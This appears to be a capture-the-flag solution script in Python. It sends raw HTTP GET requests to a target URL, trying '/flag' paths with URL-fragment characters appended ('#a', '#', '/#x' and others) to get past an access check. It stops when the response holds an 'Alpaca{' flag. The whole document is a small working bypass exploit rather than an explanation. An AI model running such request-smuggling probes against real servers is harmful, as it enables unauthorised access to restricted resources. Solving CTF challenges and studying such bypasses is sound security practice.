import socket,sys,urllib.parse
u=urllib.parse.urlsplit(sys.argv[1]);h=u.hostname;p=u.port or 80
def raw(path):
    s=socket.create_connection((h,p),timeout=10)
    s.sendall(f"GET {path} HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n".encode())
    d=b""
    while True:
        c=s.recv(4096)
        if not c:break
        d+=c
    return d.decode(errors="replace")
for path in ["/flag","/flag#a","/flag#b%d","/flag#","/flag/#x"]:
    r=raw(path);print(path,"->",r.split("\r\n\r\n",1)[-1][:120].replace("\n"," "))
    if "Alpaca{" in r:break
